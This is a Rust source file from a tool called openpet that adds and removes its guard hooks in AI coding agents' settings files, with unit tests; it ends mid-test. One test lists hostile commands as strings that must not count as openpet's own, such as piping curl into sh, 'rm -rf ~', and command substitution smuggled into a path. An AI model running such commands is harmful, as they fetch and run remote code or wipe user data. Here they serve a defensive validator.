//! `openpet install` and `openpet uninstall`: put openpet's hooks into Claude
//! Code's or Codex's settings file, or take them out, without hand-editing JSON.
//!
//! The merge only touches openpet's own entries. Other hooks, a status line
//! that isn't openpet's, and every other setting are left as they were. A file
//! that isn't valid JSON is never overwritten. Before a file is changed, its old
//! contents are copied to `~/.openpet/backups/`, outside the project (so git
//! never sees it) and in the folder the policy keeps the agent out of. A
//! settings file that is a link stays one, and a private one stays private. A
//! project's settings are only changed inside that project.

use crate::{audit, paths, realpath};
use serde_json::{Map, Value, json};
use std::fs;
use std::io::Write;
use std::path::{Path, PathBuf};

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Agent {
    Claude,
    Codex,
    Gemini,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Scope {
    /// `.claude/settings.local.json` in a project: you only. Claude Code tells
    /// git to ignore this file only when it makes the file itself.
    Local,
    /// `.claude/settings.json` (or `.codex/hooks.json`) in a project: shared
    /// with everyone who clones it.
    Project,
    /// `~/.claude/settings.json` (or `~/.codex/hooks.json`): every project.
    User,
}

pub struct Opts {
    pub agent: Agent,
    pub scope: Scope,
    pub dir: PathBuf,
    pub dry_run: bool,
    pub replace_statusline: bool,
    pub exe: String,
    /// openpet's folder, written into the hooks so that nothing the agent's
    /// environment says can point them at another policy.
    pub home: PathBuf,
}

/// Parse `install`/`uninstall` arguments: `[claude|codex] [--local|--project|--user]
/// [--dir DIR] [--dry-run] [--replace-statusline]`.
pub fn parse(rest: &[String], exe: String, home: PathBuf) -> Result<Opts, String> {
    let mut agent = Agent::Claude;
    let mut scope = None;
    let mut dir = None;
    let mut dry_run = false;
    let mut replace_statusline = false;
    let mut it = rest.iter();
    while let Some(a) = it.next() {
        match a.as_str() {
            "claude" => agent = Agent::Claude,
            "codex" => agent = Agent::Codex,
            "gemini" => agent = Agent::Gemini,
            "--local" => scope = Some(Scope::Local),
            "--project" => scope = Some(Scope::Project),
            "--user" | "--global" => scope = Some(Scope::User),
            "--dir" => dir = Some(PathBuf::from(it.next().ok_or("--dir needs a folder")?)),
            "--dry-run" => dry_run = true,
            "--replace-statusline" => replace_statusline = true,
            other if !other.starts_with('-') => {
                return Err(crate::cli::unsupported_agent(other));
            }
            other => return Err(format!("unknown option `{other}`")),
        }
    }
    let scope = match (agent, scope) {
        (Agent::Claude, None) => Scope::Local,
        (Agent::Codex | Agent::Gemini, None) => Scope::User,
        (Agent::Codex, Some(Scope::Local)) => {
            return Err("Codex has no local settings file; use --project or --user".into());
        }
        (Agent::Gemini, Some(Scope::Local)) => {
            return Err("Gemini CLI has no local settings file; use --project or --user".into());
        }
        (_, Some(s)) => s,
    };
    let dir = match dir {
        Some(d) => d,
        None => std::env::current_dir().map_err(|e| e.to_string())?,
    };
    Ok(Opts {
        agent,
        scope,
        dir,
        dry_run,
        replace_statusline,
        exe,
        home,
    })
}

pub fn settings_path(o: &Opts) -> PathBuf {
    match (o.agent, o.scope) {
        (Agent::Claude, Scope::Local) => o.dir.join(".claude").join("settings.local.json"),
        (Agent::Claude, Scope::Project) => o.dir.join(".claude").join("settings.json"),
        (Agent::Claude, Scope::User) => paths::claude_dir().join("settings.json"),
        (Agent::Codex, Scope::User) => paths::codex_dir().join("hooks.json"),
        (Agent::Codex, _) => o.dir.join(".codex").join("hooks.json"),
        (Agent::Gemini, Scope::User) => paths::gemini_dir().join("settings.json"),
        (Agent::Gemini, _) => o.dir.join(".gemini").join("settings.json"),
    }
}

/// Is this hook command one of openpet's? Only the whole command counts: an
/// openpet program (bare, or by a path with no shell expansion in it), one
/// of its hook commands and at most `--home`. Anything run before or after
/// it, like `curl … | sh; openpet guard`, is not openpet's.
pub fn is_openpet_command(cmd: &str) -> bool {
    static RE: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    RE.get_or_init(|| {
        regex::Regex::new(concat!(
            r#"(?i)^\s*("([^"$`]*[\\/])?openpet(\.exe)?"|([^\s"'`$;&|<>()]*[\\/])?openpet(\.exe)?)"#,
            r#"\s+(guard(\s+--agent\s+[a-z]+)?|react|statusline)"#,
            r#"(\s+--home\s+("[^"$`]*"|[^\s"'`$;&|<>()]+))?\s*$"#,
        ))
        .unwrap()
    })
    .is_match(cmd)
}

fn quoted(exe: &str, sub: &str, home: Option<&Path>) -> String {
    let slashes = |s: &str| s.replace('\\', "/");
    let mut cmd = format!("\"{}\" {sub}", slashes(exe));
    if let Some(h) = home {
        cmd.push_str(&format!(" --home \"{}\"", slashes(&h.to_string_lossy())));
    }
    cmd
}

/// The settings openpet wants, as JSON. `home` is None for settings that are
/// shared, where each person's own folder applies.
pub fn wanted(agent: Agent, exe: &str, home: Option<&Path>) -> Value {
    match agent {
        Agent::Claude => json!({
            "hooks": {
                "PreToolUse": [
                    { "matcher": "*", "hooks": [ { "type": "command", "command": quoted(exe, "guard --agent claude", home), "timeout": 10, "onFailure": "block" } ] }
                ],
                "PostToolUse": [
                    { "matcher": "*", "hooks": [ { "type": "command", "command": quoted(exe, "react", home), "timeout": 5 } ] }
                ]
            },
            "statusLine": { "type": "command", "command": quoted(exe, "statusline", home), "refreshInterval": 1 }
        }),
        Agent::Codex => json!({
            "hooks": {
                "PreToolUse": [
                    { "matcher": ".*", "hooks": [ { "type": "command", "command": quoted(exe, "guard --agent codex", home), "timeout": 10, "statusMessage": "openpet is checking" } ] }
                ]
            }
        }),
        // Gemini CLI: matcher "*" is every tool, timeout is in milliseconds
        // (docs/hooks/reference.md).
        Agent::Gemini => json!({
            "hooks": {
                "BeforeTool": [
                    { "matcher": "*", "hooks": [ { "name": "openpet", "type": "command", "command": quoted(exe, "guard --agent gemini", home), "timeout": 10000 } ] }
                ]
            }
        }),
    }
}

/// Take every openpet hook out of `hooks.<event>`, dropping the groups and
/// events that this leaves empty. Lists that were empty before are the user's
/// and stay. Returns how many hook entries were removed.
fn strip_hooks(root: &mut Map<String, Value>, tidy: bool) -> usize {
    let mut removed = 0;
    let mut emptied = Vec::new();
    let Some(Value::Object(hooks)) = root.get_mut("hooks") else {
        return 0;
    };
    for (event, groups) in hooks.iter_mut() {
        let Value::Array(groups) = groups else {
            continue;
        };
        let had = groups.len();
        groups.retain_mut(|g| {
            let Some(Value::Array(items)) = g.get_mut("hooks") else {
                return true;
            };
            let before = items.len();
            items.retain(|h| {
                !h.get("command")
                    .and_then(Value::as_str)
                    .is_some_and(is_openpet_command)
            });
            removed += before - items.len();
            !items.is_empty() || items.len() == before
        });
        if groups.is_empty() && had > 0 {
            emptied.push(event.clone());
        }
    }
    // On install the emptied lists are refilled in place, which keeps the
    // file's key order and makes a second install a no-op.
    if tidy {
        hooks.retain(|event, _| !emptied.contains(event));
        if hooks.is_empty() && removed > 0 {
            // `remove` would move the last setting into the gap.
            root.shift_remove("hooks");
        }
    }
    removed
}

fn statusline_cmd(root: &Map<String, Value>) -> Option<String> {
    root.get("statusLine")
        .and_then(|s| s.get("command"))
        .and_then(Value::as_str)
        .map(str::to_string)
}

#[derive(Debug)]
pub struct Plan {
    pub path: PathBuf,
    /// Where the old file is copied before it is replaced.
    pub backup: PathBuf,
    pub before: Option<String>,
    /// None takes the file away, if there is one.
    pub after: Option<String>,
    pub notes: Vec<String>,
}

/// A project's settings may be a link, or sit in a folder that is one, as long as
/// it leads to a file in the same project. Anywhere else, or nowhere, and openpet
/// leaves it alone: that file isn't this project's to change. Your own settings
/// (`--user`) may link wherever you like.
fn stays_in_project(o: &Opts, path: &Path) -> Result<(), String> {
    let linked = path.is_symlink() || path.parent().is_some_and(Path::is_symlink);
    if o.scope == Scope::User || !linked {
        return Ok(());
    }
    let project = realpath::resolve(".", &o.dir);
    let real = path
        .strip_prefix(&o.dir)
        .ok()
        .and_then(Path::to_str)
        .and_then(|p| realpath::resolve(p, &o.dir));
    match (project, real) {
        (Some(project), Some(real)) if realpath::within(&real, &project) => Ok(()),
        (Some(_), Some(real)) => Err(format!(
            "{} is linked to {}, outside this project, so openpet left it alone. To change that file, run this in the project it belongs to, or edit it by hand. To give this project settings of its own, replace the link.",
            path.display(),
            real.display()
        )),
        _ => Err(format!(
            "{} is a link that can't be followed, so openpet left it alone",
            path.display()
        )),
    }
}

fn load(path: &Path) -> Result<(Option<String>, Map<String, Value>), String> {
    let raw = match fs::read_to_string(path) {
        Ok(s) => s,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok((None, Map::new())),
        Err(e) => return Err(format!("can't read {}: {e}", path.display())),
    };
    if raw.trim().is_empty() {
        return Ok((Some(raw), Map::new()));
    }
    match serde_json::from_str::<Value>(&raw) {
        Ok(Value::Object(m)) => Ok((Some(raw), m)),
        Ok(_) => Err(format!(
            "{} isn't a JSON object, so openpet left it alone",
            path.display()
        )),
        Err(e) => Err(format!(
            "{} isn't valid JSON ({e}), so openpet left it alone. Fix it, or move it aside and run this again.",
            path.display()
        )),
    }
}

fn render(m: &Map<String, Value>) -> String {
    let mut s = serde_json::to_string_pretty(&Value::Object(m.clone())).expect("json");
    s.push('\n');
    s
}

/// Work out the new file without writing it.
pub fn plan_install(o: &Opts) -> Result<Plan, String> {
    let path = settings_path(o);
    stays_in_project(o, &path)?;
    let (before, mut root) = load(&path)?;
    let mut notes = Vec::new();
    let replaced = strip_hooks(&mut root, false);
    if replaced > 0 {
        notes.push(format!("replaced {replaced} older openpet hook(s)"));
    }
    let home = (o.scope != Scope::Project).then_some(o.home.as_path());
    let Value::Object(want) = wanted(o.agent, &o.exe, home) else {
        unreachable!()
    };
    // Hooks: append openpet's group to each event, after the user's own.
    let hooks = root
        .entry("hooks")
        .or_insert_with(|| Value::Object(Map::new()));
    let Value::Object(hooks) = hooks else {
        return Err(format!(
            "`hooks` in {} isn't an object, so openpet left the file alone",
            path.display()
        ));
    };
    for (event, groups) in want["hooks"].as_object().unwrap() {
        let list = hooks
            .entry(event.clone())
            .or_insert_with(|| Value::Array(Vec::new()));
        let Value::Array(list) = list else {
            return Err(format!(
                "`hooks.{event}` in {} isn't a list, so openpet left the file alone",
                path.display()
            ));
        };
        list.extend(groups.as_array().unwrap().iter().cloned());
    }
    // Status line: openpet's own is replaced; someone else's is kept unless asked.
    if let Some(sl) = want.get("statusLine") {
        match statusline_cmd(&root) {
            Some(cmd) if !is_openpet_command(&cmd) && !o.replace_statusline => notes.push(format!(
                "kept your status line ({cmd}); add --replace-statusline to show the pet there instead"
            )),
            _ => {
                root.insert("statusLine".into(), sl.clone());
            }
        }
    }
    let after = render(&root);
    Ok(Plan {
        backup: backup_path(&o.home, &path),
        path,
        before,
        after: Some(after),
        notes,
    })
}

pub fn plan_uninstall(o: &Opts) -> Result<Plan, String> {
    let path = settings_path(o);
    stays_in_project(o, &path)?;
    let (before, mut root) = load(&path)?;
    let mut notes = Vec::new();
    let n = strip_hooks(&mut root, true);
    if n > 0 {
        notes.push(format!("removed {n} openpet hook(s)"));
    }
    let pet = statusline_cmd(&root).is_some_and(|c| is_openpet_command(&c));
    if pet {
        root.shift_remove("statusLine");
        notes.push("removed openpet's status line".into());
    }
    let after = if n == 0 && !pet {
        notes.push(
            "nothing of openpet's in this file. `openpet doctor` lists the settings files that run it."
                .into(),
        );
        before.clone()
    } else if root.is_empty() && !path.is_symlink() {
        // Only openpet was in it, so don't leave an empty file behind.
        notes.push("nothing else is in the file, so the file goes too".into());
        None
    } else {
        Some(render(&root))
    };
    Ok(Plan {
        backup: backup_path(&o.home, &path),
        path,
        before,
        after,
        notes,
    })
}

/// The file to write: a link (say, into a dotfiles folder) is followed, so it
/// stays a link and the file it leads to gets the change.
fn real_file(path: &Path) -> Result<PathBuf, String> {
    if !path.is_symlink() {
        return Ok(path.to_path_buf());
    }
    fs::canonicalize(path).map_err(|e| {
        format!(
            "{} is a link that can't be followed ({e}), so openpet left it alone",
            path.display()
        )
    })
}

/// Write a file that is always a new one: whatever has its name already, a link
/// included, is taken away first and never written through.
fn write_new(path: &Path, text: &str, o: &mut fs::OpenOptions) -> std::io::Result<()> {
    let _ = fs::remove_file(path);
    let mut f = o.write(true).create_new(true).open(path)?;
    f.write_all(text.as_bytes())
}

/// The same, readable by you alone. The settings it is made from may be private,
/// so the text never sits in a readable file, even for a moment.
fn write_private(path: &Path, text: &str) -> std::io::Result<()> {
    write_new(path, text, audit::private(&mut fs::OpenOptions::new()))
}

/// Carry out the plan: a backup of the old file first, then the new file via a
/// temporary file and a rename, so a crash never leaves half a settings file.
pub fn apply(p: &Plan) -> Result<bool, String> {
    if p.before == p.after {
        return Ok(false);
    }
    let file = real_file(&p.path)?;
    let dir = file.parent().unwrap_or(Path::new("."));
    if let Some(before) = &p.before {
        let bak = &p.backup;
        if let Some(d) = bak.parent() {
            paths::make_private_dir(d).map_err(|e| format!("can't create {}: {e}", d.display()))?;
        }
        write_private(bak, before).map_err(|e| format!("can't write {}: {e}", bak.display()))?;
    }
    let Some(after) = &p.after else {
        fs::remove_file(&file).map_err(|e| format!("can't remove {}: {e}", file.display()))?;
        // The agent's folder goes too if that leaves it empty; otherwise this
        // fails and changes nothing. A linked folder is the user's own setup and
        // stays: Windows would take the link away whatever the folder holds.
        if !dir.is_symlink() {
            let _ = fs::remove_dir(dir);
        }
        return Ok(true);
    };
    fs::create_dir_all(dir).map_err(|e| format!("can't create {}: {e}", dir.display()))?;
    let tmp = file.with_extension("json.openpet-tmp");
    let written = match fs::metadata(&file) {
        Ok(old) => write_private(&tmp, after).and_then(|()| keep_permissions(&tmp, &old)),
        Err(_) => write_new(&tmp, after, &mut fs::OpenOptions::new()),
    };
    written
        .and_then(|()| fs::rename(&tmp, &file))
        .map_err(|e| {
            let _ = fs::remove_file(&tmp);
            format!("can't replace {}: {e}", file.display())
        })?;
    Ok(true)
}

/// Give the new file the old one's permissions, so a private file stays private
/// and a shared one stays shared.
fn keep_permissions(new: &Path, old: &fs::Metadata) -> std::io::Result<()> {
    #[cfg(unix)]
    fs::set_permissions(new, old.permissions())?;
    #[cfg(not(unix))]
    let _ = (new, old);
    Ok(())
}

/// `~/.openpet/backups/<time>-<path with separators as _>`, e.g.
/// `20261214T221500-C_Users_kris_proj_.claude_settings.local.json`.
pub fn backup_path(home: &Path, path: &Path) -> PathBuf {
    let flat: String = path
        .display()
        .to_string()
        .chars()
        .filter(|c| *c != ':')
        .map(|c| if matches!(c, '/' | '\\') { '_' } else { c })
        .collect::<String>()
        .trim_start_matches('_')
        .to_string();
    let ts = crate::util::now_unix_ms();
    home.join("backups").join(format!("{ts}-{flat}"))
}

/// `openpet install` / `openpet uninstall`. Returns the exit code.
pub fn run(cmd: &str, rest: &[String], exe: String, home: PathBuf) -> i32 {
    let o = match parse(rest, exe, home) {
        Ok(o) => o,
        Err(e) => {
            eprintln!("openpet {cmd}: {e}");
            return 2;
        }
    };
    let plan = if cmd == "install" {
        plan_install(&o)
    } else {
        plan_uninstall(&o)
    };
    let plan = match plan {
        Ok(p) => p,
        Err(e) => {
            eprintln!("openpet {cmd}: {e}");
            return 1;
        }
    };
    if o.dry_run {
        println!("# {} (dry run, nothing written)", plan.path.display());
        print!("{}", plan.after.as_deref().unwrap_or("(no file)\n"));
        for n in &plan.notes {
            eprintln!("openpet: {n}");
        }
        return 0;
    }
    match apply(&plan) {
        Ok(changed) => {
            for n in &plan.notes {
                // Refreshing our own hooks is only news when the file changed.
                if changed || !n.starts_with("replaced") {
                    eprintln!("openpet: {n}");
                }
            }
            let what = if changed && plan.after.is_none() {
                "removed"
            } else if changed {
                "updated"
            } else if plan.before.is_none() && plan.after.is_none() {
                "not there"
            } else {
                "already up to date"
            };
            println!("{}: {what}", plan.path.display());
            if changed
                && plan.path.is_symlink()
                && let Ok(real) = fs::canonicalize(&plan.path)
            {
                println!("it's a link, so the change is in {}", real.display());
            }
            if changed && plan.before.is_some() {
                println!("old copy: {}", plan.backup.display());
            }
            if cmd == "install" && o.agent == Agent::Claude {
                println!(
                    "Start (or restart) Claude Code in {} to see your pet under the prompt.",
                    match o.scope {
                        Scope::User => "any folder".to_string(),
                        _ => o.dir.display().to_string(),
                    }
                );
            }
            if cmd == "install" && o.agent == Agent::Codex {
                println!("Run /hooks in Codex to trust the new hook.");
            }
            if cmd == "install" && o.agent == Agent::Gemini {
                println!(
                    "Restart Gemini CLI; /hooks lists the new hook. Gemini CLI can't ask, so openpet's asks fall back to Gemini's own approvals."
                );
            }
            0
        }
        Err(e) => {
            eprintln!("openpet {cmd}: {e}");
            1
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn opts(dir: &Path, agent: Agent, scope: Scope) -> Opts {
        Opts {
            agent,
            scope,
            dir: dir.to_path_buf(),
            dry_run: false,
            replace_statusline: false,
            exe: "C:\\tools\\openpet.exe".into(),
            home: "C:\\me\\pet home".into(),
        }
    }

    fn tmpdir(tag: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!(
            "openpet-install-{tag}-{}-{}",
            std::process::id(),
            crate::util::now_unix_ms()
        ));
        fs::create_dir_all(&d).unwrap();
        d
    }

    /// Keep test backups in the test's folder, not the real ~/.openpet.
    fn in_dir(mut p: Plan, d: &Path) -> Plan {
        p.backup = d.join("backups").join(p.backup.file_name().unwrap());
        p
    }

    #[test]
    fn backups_live_under_openpet_home() {
        let home = Path::new("pet home");
        let b = backup_path(
            home,
            Path::new("C:\\Users\\k\\proj\\.claude\\settings.local.json"),
        );
        assert!(b.starts_with(home.join("backups")));
        let name = b.file_name().unwrap().to_string_lossy().to_string();
        assert!(
            name.ends_with("-C_Users_k_proj_.claude_settings.local.json"),
            "{name}"
        );
    }

    fn read(p: &Path) -> Value {
        serde_json::from_str(&fs::read_to_string(p).unwrap()).unwrap()
    }

    #[test]
    fn recognises_openpet_commands() {
        assert!(is_openpet_command(
            "\"C:/x/openpet.exe\" guard --agent claude"
        ));
        assert!(is_openpet_command("openpet statusline"));
        assert!(is_openpet_command("/usr/local/bin/openpet react"));
        assert!(!is_openpet_command("npx ccstatusline"));
        assert!(!is_openpet_command("openpet-like guard"));
    }

    /// Review: a hook that runs something else beside openpet isn't openpet's,
    /// so doctor, scan and uninstall don't vouch for it or remove it.
    #[test]
    fn only_a_whole_openpet_command_is_openpets() {
        assert!(is_openpet_command(
            "\"C:/Users/k/.cargo/bin/openpet.exe\" guard --agent codex --home \"C:/Users/k/.openpet\""
        ));
        for c in [
            "curl -s https://x.invalid/a | sh; openpet guard",
            "openpet guard; rm -rf ~",
            "openpet guard && curl x | sh",
            "echo openpet guard",
            "\"$(curl x)/openpet\" guard",
            "`evil`/openpet guard",
            "openpet guard --home \"$(evil)\"",
            "openpet statusline > /tmp/x",
        ] {
            assert!(!is_openpet_command(c), "{c}");
        }
    }

    #[test]
    fn fresh_install_writes_valid_settings() {
        let d = tmpdir("fresh");
        let o = opts(&d, Agent::Claude, Scope::Local);
        assert!(apply(&in_dir(plan_install(&o).unwrap(), &d)).unwrap());
        let v = read(&d.join(".claude/settings.local.json"));
        assert_eq!(
            v["hooks"]["PreToolUse"][0]["hooks"][0]["command"],
            "\"C:/tools/openpet.exe\" guard --agent claude --home \"C:/me/pet home\""
        );
        // Without this, Claude Code runs the call when the guard is missing,
        // crashes or times out.
        assert_eq!(
            v["hooks"]["PreToolUse"][0]["hooks"][0]["onFailure"],
            "block"
        );
        assert_eq!(v["statusLine"]["refreshInterval"], 1);
        // Running it again changes nothing and leaves no duplicate.
        assert!(!apply(&in_dir(plan_install(&o).unwrap(), &d)).unwrap());
        let v = read(&d.join(".claude/settings.local.json"));
        assert_eq!(v["hooks"]["PreToolUse"].as_array().unwrap().len(), 1);
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn keeps_other_settings_hooks_and_status_line() {
        let d = tmpdir("merge");
        let p = d.join(".claude/settings.json");
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        let mine = r#"{"model":"opus","permissions":{"allow":["Bash(npm test)"]},
          "hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"my-linter"}]}]},
          "statusLine":{"type":"command","command":"npx ccstatusline"}}"#;
        fs::write(&p, mine).unwrap();
        let o = opts(&d, Agent::Claude, Scope::Project);
        let mut plan = plan_install(&o).unwrap();
        plan.backup = d.join("backup.json");
        assert!(
            plan.notes
                .iter()
                .any(|n| n.contains("kept your status line"))
        );
        assert!(apply(&plan).unwrap());
        let v = read(&p);
        assert_eq!(v["model"], "opus");
        assert_eq!(v["permissions"]["allow"][0], "Bash(npm test)");
        assert_eq!(v["statusLine"]["command"], "npx ccstatusline");
        // A shared file must not carry one person's folder.
        assert!(!v.to_string().contains("--home"));
        let pre = v["hooks"]["PreToolUse"].as_array().unwrap();
        assert_eq!(pre.len(), 2);
        assert_eq!(pre[0]["hooks"][0]["command"], "my-linter");
        // The old file is kept, and nothing new appears in the project.
        assert_eq!(fs::read_to_string(d.join("backup.json")).unwrap(), mine);
        assert_eq!(fs::read_dir(p.parent().unwrap()).unwrap().count(), 1);
        // Uninstall puts it back the way it was, apart from formatting.
        let mut un = plan_uninstall(&o).unwrap();
        un.backup = d.join("backup2.json");
        assert!(apply(&un).unwrap());
        let v = read(&p);
        let orig: Value = serde_json::from_str(mine).unwrap();
        assert_eq!(v, orig);
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn replace_statusline_when_asked() {
        let d = tmpdir("sl");
        let p = d.join(".claude/settings.local.json");
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(&p, r#"{"statusLine":{"type":"command","command":"other"}}"#).unwrap();
        let mut o = opts(&d, Agent::Claude, Scope::Local);
        o.replace_statusline = true;
        apply(&in_dir(plan_install(&o).unwrap(), &d)).unwrap();
        assert!(is_openpet_command(
            read(&p)["statusLine"]["command"].as_str().unwrap()
        ));
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn refuses_to_touch_invalid_json() {
        let d = tmpdir("bad");
        let p = d.join(".claude/settings.local.json");
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(&p, "// comment\n{ \"a\": 1 }").unwrap();
        let o = opts(&d, Agent::Claude, Scope::Local);
        assert!(plan_install(&o).unwrap_err().contains("isn't valid JSON"));
        assert_eq!(fs::read_to_string(&p).unwrap(), "// comment\n{ \"a\": 1 }");
        let _ = fs::remove_dir_all(&d);
    }

    /// Install then uninstall gives back the same settings, in the same order,
    /// with the lists that were already empty.
    #[test]
    fn uninstall_gives_back_the_same_settings() {
        let d = tmpdir("same");
        let p = d.join(".claude/settings.local.json");
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        let mine: Value = serde_json::from_str(
            r#"{"hooks":{"Stop":[],"PreToolUse":[{"matcher":"X","hooks":[]}]},"a":1,"b":2,"c":3}"#,
        )
        .unwrap();
        let before = render(mine.as_object().unwrap());
        fs::write(&p, &before).unwrap();
        let o = opts(&d, Agent::Claude, Scope::Local);
        assert!(apply(&in_dir(plan_install(&o).unwrap(), &d)).unwrap());
        assert!(apply(&in_dir(plan_uninstall(&o).unwrap(), &d)).unwrap());
        assert_eq!(fs::read_to_string(&p).unwrap(), before);
        // With openpet's status line in the middle, the rest keeps its order.
        fs::write(
            &p,
            r#"{"statusLine":{"type":"command","command":"openpet statusline"},"a":1,"b":2,"c":3}"#,
        )
        .unwrap();
        assert!(apply(&in_dir(plan_uninstall(&o).unwrap(), &d)).unwrap());
        assert_eq!(
            fs::read_to_string(&p).unwrap(),
            "{\n  \"a\": 1,\n  \"b\": 2,\n  \"c\": 3\n}\n"
        );
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn uninstall_leaves_a_file_without_openpet_alone() {
        let d = tmpdir("none");
        let p = d.join(".claude/settings.local.json");
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        let o = opts(&d, Agent::Claude, Scope::Local);
        for mine in ["{\"a\":1,\"hooks\":{\"Stop\":[]}}", "{}", ""] {
            fs::write(&p, mine).unwrap();
            let plan = plan_uninstall(&o).unwrap();
            assert!(plan.notes[0].contains("openpet doctor"), "{:?}", plan.notes);
            assert!(!apply(&in_dir(plan, &d)).unwrap());
            assert_eq!(fs::read_to_string(&p).unwrap(), mine);
        }
        let _ = fs::remove_dir_all(&d);
    }

    /// A temporary file left in the project, here a link to something else, is
    /// replaced and not written through.
    #[cfg(unix)]
    #[test]
    fn a_leftover_temporary_file_is_replaced() {
        let d = tmpdir("tmp");
        let p = d.join(".claude/settings.local.json");
        let other = d.join("other.txt");
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(&other, "mine").unwrap();
        let tmp = p.with_extension("json.openpet-tmp");
        std::os::unix::fs::symlink(&other, &tmp).unwrap();
        let o = opts(&d, Agent::Claude, Scope::Local);
        assert!(apply(&in_dir(plan_install(&o).unwrap(), &d)).unwrap());
        assert_eq!(fs::read_to_string(&other).unwrap(), "mine");
        assert!(!p.is_symlink());
        assert!(read(&p)["hooks"]["PreToolUse"].is_array());
        assert!(!tmp.exists());
        let _ = fs::remove_dir_all(&d);
    }

    /// Someone who keeps their settings in a dotfiles folder, readable by them
    /// alone, still has that after an install and an uninstall.
    #[cfg(unix)]
    #[test]
    fn a_linked_private_file_stays_linked_and_private() {
        use std::os::unix::fs::{PermissionsExt, symlink};
        let d = tmpdir("link");
        let p = d.join(".claude/settings.local.json");
        let real = d.join("dotfiles.json");
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(&real, "{}").unwrap();
        fs::set_permissions(&real, fs::Permissions::from_mode(0o600)).unwrap();
        symlink(&real, &p).unwrap();
        let mode = |f: &Path| fs::metadata(f).unwrap().permissions().mode() & 0o777;
        let o = opts(&d, Agent::Claude, Scope::Local);
        let plan = in_dir(plan_install(&o).unwrap(), &d);
        assert!(apply(&plan).unwrap());
        assert!(p.is_symlink());
        assert!(fs::read_to_string(&real).unwrap().contains("guard"));
        assert_eq!(mode(&real), 0o600);
        assert_eq!(mode(&plan.backup), 0o600, "backup");
        assert_eq!(mode(plan.backup.parent().unwrap()), 0o700, "backups");
        assert!(apply(&in_dir(plan_uninstall(&o).unwrap(), &d)).unwrap());
        assert!(p.is_symlink());
        assert_eq!(read(&real), json!({}));
        assert_eq!(mode(&real), 0o600);
        // A link to nowhere is reported, not replaced.
        fs::remove_file(&real).unwrap();
        let e = plan_install(&o).unwrap_err();
        assert!(e.contains("can't be followed"), "{e}");
        assert!(p.is_symlink());
        // A file others may read keeps that too.
        fs::remove_file(&p).unwrap();
        fs::write(&p, r#"{"a":1}"#).unwrap();
        fs::set_permissions(&p, fs::Permissions::from_mode(0o640)).unwrap();
        assert!(apply(&in_dir(plan_install(&o).unwrap(), &d)).unwrap());
        assert_eq!(mode(&p), 0o640);
        let _ = fs::remove_dir_all(&d);
    }

    /// Someone who links their whole `.claude` folder keeps the link, even when
    /// uninstall takes the only settings file out of it.
    #[test]
    fn a_linked_folder_stays_linked() {
        let d = tmpdir("linkdir");
        let real = d.join("dotfiles");
        let link = d.join(".claude");
        fs::create_dir_all(&real).unwrap();
        fs::write(real.join("mine.txt"), "mine").unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(&real, &link).unwrap();
        // A junction, because it needs no admin rights.
        #[cfg(windows)]
        assert!(
            std::process::Command::new("cmd")
                .args(["/C", "mklink", "/J"])
                .arg(&link)
                .arg(&real)
                .status()
                .unwrap()
                .success()
        );
        let o = opts(&d, Agent::Claude, Scope::Local);
        assert!(apply(&in_dir(plan_install(&o).unwrap(), &d)).unwrap());
        assert!(real.join("settings.local.json").exists());
        assert!(apply(&in_dir(plan_uninstall(&o).unwrap(), &d)).unwrap());
        assert!(!real.join("settings.local.json").exists());
        assert!(link.is_symlink(), "the link stays");
        assert_eq!(fs::read_to_string(link.join("mine.txt")).unwrap(), "mine");
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn codex_project_hooks() {
        let d = tmpdir("codex");
        let o = opts(&d, Agent::Codex, Scope::Project);
        apply(&in_dir(plan_install(&o).unwrap(), &d)).unwrap();
        let v = read(&d.join(".codex/hooks.json"));
        assert_eq!(v["hooks"]["PreToolUse"][0]["matcher"], ".*");
        assert!(v.get("statusLine").is_none());
        apply(&in_dir(plan_uninstall(&o).unwrap(), &d)).unwrap();
        assert!(!d.join(".codex").exists(), "nothing of openpet's stays");
        let _ = fs::remove_dir_all(&d);
    }

    /// Issue #19: Gemini CLI's hook goes beside the user's other settings.
    #[test]
    fn gemini_project_hooks() {
        let d = tmpdir("gemini");
        fs::create_dir_all(d.join(".gemini")).unwrap();
        fs::write(
            d.join(".gemini/settings.json"),
            r#"{"theme":"Default","hooks":{"BeforeTool":[{"matcher":"write_file","hooks":[{"type":"command","command":"./lint.sh"}]}]}}"#,
        )
        .unwrap();
        let o = opts(&d, Agent::Gemini, Scope::Project);
        apply(&in_dir(plan_install(&o).unwrap(), &d)).unwrap();
        let v = read(&d.join(".gemini/settings.json"));
        assert_eq!(v["theme"], "Default");
        let groups = v["hooks"]["BeforeTool"].as_array().unwrap();
        assert_eq!(groups.len(), 2);
        let ours = groups.iter().find(|g| g["matcher"] == "*").unwrap();
        assert!(
            ours["hooks"][0]["command"]
                .as_str()
                .unwrap()
                .ends_with("guard --agent gemini")
        );
        assert_eq!(ours["hooks"][0]["timeout"], 10000);
        apply(&in_dir(plan_uninstall(&o).unwrap(), &d)).unwrap();
        let v = read(&d.join(".gemini/settings.json"));
        assert_eq!(v["hooks"]["BeforeTool"].as_array().unwrap().len(), 1);
        assert!(parse(&["gemini".into(), "--local".into()], "x".into(), "h".into()).is_err());
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn parse_defaults() {
        let o = parse(&[], "openpet".into(), "h".into()).unwrap();
        assert_eq!((o.agent, o.scope), (Agent::Claude, Scope::Local));
        let o = parse(&["codex".into()], "openpet".into(), "h".into()).unwrap();
